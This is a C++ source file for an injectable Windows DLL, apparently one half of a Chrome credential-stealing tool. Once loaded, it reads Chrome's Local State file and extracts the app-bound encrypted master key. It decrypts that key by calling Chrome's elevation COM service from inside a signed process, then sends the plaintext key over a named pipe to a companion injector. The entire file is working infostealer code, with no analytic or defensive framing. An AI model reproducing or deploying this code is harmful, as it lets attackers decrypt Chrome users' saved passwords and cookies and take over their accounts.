#include <windows.h>
#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <wincrypt.h>
#include <comdef.h>
#include <filesystem>

#include <ShlObj.h>
#include <wrl/client.h>
#include <bcrypt.h>
#include <Lmcons.h>
#include <crtdbg.h>

#include <sstream>
#include <iomanip>
#include <tlhelp32.h>
#include <algorithm>
#include <memory>
#include <optional>
#include <stdexcept>
#include <functional>
#include <any>
#include <unordered_map>
#include <set>
#include <wintrust.h>
#include <softpub.h>
#include <mscat.h>

#pragma comment (lib, "crypt32")
#pragma comment(lib, "wintrust")
#pragma comment(lib, "Crypt32.lib")
#pragma comment(lib, "Ole32.lib")
#pragma comment(lib, "OleAut32.lib")
#pragma comment(lib, "Shell32.lib")

namespace fs = std::filesystem;
void ShowMessage() {
    MessageBoxA(NULL, "Hack Success! DLL Injected!", "Notification", MB_OK | MB_ICONINFORMATION);
}

const CLSID CLSID_ChromeElevationService = { 0x708860E0, 0xF641, 0x4611, { 0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B } };
const IID IID_IElevationService = { 0x463ABECF, 0x410D, 0x407F, { 0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8 } };
MIDL_INTERFACE("463ABECF-410D-407F-8AF5-0DF35A005CC8")
IElevationService : public IUnknown
{
public:
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const WCHAR*, const WCHAR*, const WCHAR*, const WCHAR*, DWORD, ULONG_PTR*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(DWORD protectionLevel, const BSTR plaintext, BSTR* ciphertext, DWORD* error) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(const BSTR ciphertext, BSTR* plaintext, DWORD* error) = 0;
};

std::vector<BYTE> Base64Decode(const std::string& input) {
    DWORD size = 0;
    if (!CryptStringToBinaryA(input.c_str(), 0, CRYPT_STRING_BASE64, NULL, &size, NULL, NULL)) return {};
    std::vector<BYTE> data(size);
    CryptStringToBinaryA(input.c_str(), 0, CRYPT_STRING_BASE64, data.data(), &size, NULL, NULL);
    return data;
}

std::string GetLocalStatePath() {
    char path[MAX_PATH];
    DWORD result = GetEnvironmentVariableA("LOCALAPPDATA", path, MAX_PATH);

    if (result == 0) {
        return "";
    }
    lstrcatA(path, "\\Google\\Chrome\\User Data\\Local State");
    if (!fs::exists(path))
    {
        throw std::runtime_error("[-] Local State file not found");
    }
    
    return path;
}

void SendKeyToInjector(std::string dataToSend) {
    HANDLE hPipe = INVALID_HANDLE_VALUE;

    for (int i = 0; i < 5; i++) {
        hPipe = CreateFileA(
            "\\\\.\\pipe\\ChromeKeyPipe",
            GENERIC_WRITE,              
            0,                         
            NULL,
            OPEN_EXISTING,              
            0,
            NULL
        );
        if (hPipe != INVALID_HANDLE_VALUE) break;
        Sleep(100);
    }
    if (hPipe != INVALID_HANDLE_VALUE) {
        DWORD bytesWritten;
        WriteFile(hPipe, dataToSend.c_str(), dataToSend.length(), &bytesWritten, NULL);
        CloseHandle(hPipe);
    }
    else {
        OutputDebugStringA("[DLL] Could not connect to pipe!");
    }
}

std::string GetProcessSignatureStatus() {
    WCHAR szPath[MAX_PATH];
    if (GetModuleFileNameW(NULL, szPath, MAX_PATH) == 0) {
        return "ERROR:CannotGetPath";
    }
    char pathBuf[MAX_PATH * 2];
    size_t convertedChars = 0;
    wcstombs_s(&convertedChars, pathBuf, sizeof(pathBuf), szPath, _TRUNCATE);
    std::string processPath(pathBuf);
    WINTRUST_FILE_INFO FileData = { 0 };
    FileData.cbStruct = sizeof(WINTRUST_FILE_INFO);
    FileData.pcwszFilePath = szPath;
    FileData.hFile = NULL;
    FileData.pgKnownSubject = NULL;
    GUID WVTPolicyGUID = WINTRUST_ACTION_GENERIC_VERIFY_V2;
    WINTRUST_DATA WinTrustData = { 0 };
    WinTrustData.cbStruct = sizeof(WinTrustData);
    WinTrustData.pPolicyCallbackData = NULL;
    WinTrustData.pSIPClientData = NULL;
    WinTrustData.dwUIChoice = WTD_UI_NONE;
    WinTrustData.fdwRevocationChecks = WTD_REVOKE_NONE;
    WinTrustData.dwUnionChoice = WTD_CHOICE_FILE;
    WinTrustData.dwStateAction = WTD_STATEACTION_VERIFY;
    WinTrustData.hWVTStateData = NULL;
    WinTrustData.pwszURLReference = NULL;
    WinTrustData.dwProvFlags = WTD_SAFER_FLAG;
    WinTrustData.dwUIContext = 0;
    WinTrustData.pFile = &FileData;
    LONG lStatus = WinVerifyTrust(NULL, &WVTPolicyGUID, &WinTrustData);
    std::string result = "PATH:" + processPath + "|SIG:";
    if (lStatus == ERROR_SUCCESS) {
        result += "VALID|TRUSTED";
    }
    else if (lStatus == TRUST_E_NOSIGNATURE) {
        result += "INVALID|NO_SIGNATURE";
    }
    else if (lStatus == TRUST_E_EXPLICIT_DISTRUST) {
        result += "INVALID|DISTRUSTED";
    }
    else if (lStatus == TRUST_E_SUBJECT_NOT_TRUSTED) {
        result += "INVALID|SUBJECT_NOT_TRUSTED";
    }
    else {
        result += "INVALID|UNKNOWN_ERROR_" + std::to_string(lStatus);
    }
    WinTrustData.dwStateAction = WTD_STATEACTION_CLOSE;
    WinVerifyTrust(NULL, &WVTPolicyGUID, &WinTrustData);
    return result;
}

using Microsoft::WRL::ComPtr;

const uint8_t KEY_PREFIX[] = { 'A', 'P', 'P', 'B' };

std::vector<uint8_t> GetEncryptedMasterKey(const std::string& localStatePath)
{
    std::ifstream f(localStatePath, std::ios::binary);
    if (!f)
        throw std::runtime_error("Could not open Local State file.");

    std::string content((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());

    const std::string tag = "\"app_bound_encrypted_key\":\"";
    size_t pos = content.find(tag);
    if (pos == std::string::npos)
        throw std::runtime_error("app_bound_encrypted_key not found.");

    pos += tag.length();
    size_t end_pos = content.find('"', pos);
    if (end_pos == std::string::npos)
        throw std::runtime_error("Malformed app_bound_encrypted_key.");

    std::string base64String = content.substr(pos, end_pos - pos);
    std::vector<BYTE> decodedData = Base64Decode(base64String);

    if (decodedData.empty())
        throw std::runtime_error("Base64 decoding of key failed.");

    if (decodedData.size() < sizeof(KEY_PREFIX) || memcmp(decodedData.data(), KEY_PREFIX, sizeof(KEY_PREFIX)) != 0)
    {
        throw std::runtime_error("Key prefix validation failed (Not APPB).");
    }
    return { decodedData.begin() + sizeof(KEY_PREFIX), decodedData.end() };
}

void MainPayload()
{
    HRESULT hr = CoInitialize(NULL);
    if (FAILED(hr)) return;

    try
    {
        std::string sigStatus = GetProcessSignatureStatus();
        //SendKeyToInjector("SIG_CHECK:" + sigStatus);
        if (sigStatus.find("VALID") == std::string::npos) {
            throw std::runtime_error("Process signature validation failed.");
        }
        std::string localStatePath = GetLocalStatePath();
        if (localStatePath.empty()) throw std::runtime_error("Local State path not found.");

        std::vector<uint8_t> realCiphertext = GetEncryptedMasterKey(localStatePath);

        ComPtr<IElevationService> elevator;

        hr = CoCreateInstance(CLSID_ChromeElevationService, nullptr, CLSCTX_LOCAL_SERVER, IID_IElevationService, &elevator);
        if (FAILED(hr)) {
            std::ostringstream oss;
            oss << "Failed to create COM instance. HRESULT: 0x" << std::hex << hr;
            throw std::runtime_error(oss.str());
        }

        hr = CoSetProxyBlanket(
            elevator.Get(),
            RPC_C_AUTHN_DEFAULT,
            RPC_C_AUTHZ_DEFAULT,
            COLE_DEFAULT_PRINCIPAL,
            RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
            RPC_C_IMP_LEVEL_IMPERSONATE,
            nullptr,
            EOAC_DYNAMIC_CLOAKING
        );

        if (FAILED(hr)) {
            SendKeyToInjector("[-] Warning: CoSetProxyBlanket failed, continuing anyway");
        }

        BSTR bstrInput = SysAllocStringByteLen(reinterpret_cast<const char*>(realCiphertext.data()), (UINT)realCiphertext.size());
        BSTR bstrOutput = NULL;
        DWORD dwError = 0;
      
        hr = elevator->DecryptData(bstrInput, &bstrOutput, &dwError);
        SysFreeString(bstrInput);
        if (SUCCEEDED(hr) && bstrOutput)
        {
            BYTE* ptrKey = (BYTE*)bstrOutput;
            UINT lenKey = SysStringByteLen(bstrOutput); 
            SendKeyToInjector((char*)bstrOutput);
            SysFreeString(bstrOutput);
        }
        else
        {
            SendKeyToInjector("Error");
        }
    }
    catch (const std::exception& e)
    {
        std::string errorMsg = e.what();
        SendKeyToInjector(errorMsg);
        MessageBoxA(NULL, errorMsg.c_str(), "Error", MB_ICONERROR);
    }

    CoUninitialize();
}

DWORD WINAPI WatchdogThread(LPVOID lpParam) {
    HMODULE hUser32 = NULL;
    HMODULE hOle32 = NULL;
    Sleep(5000);
    MainPayload();
    return 0;
}

// Entry Point
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        CreateThread(NULL, 0, WatchdogThread, NULL, 0, NULL);
    }
    return TRUE;
}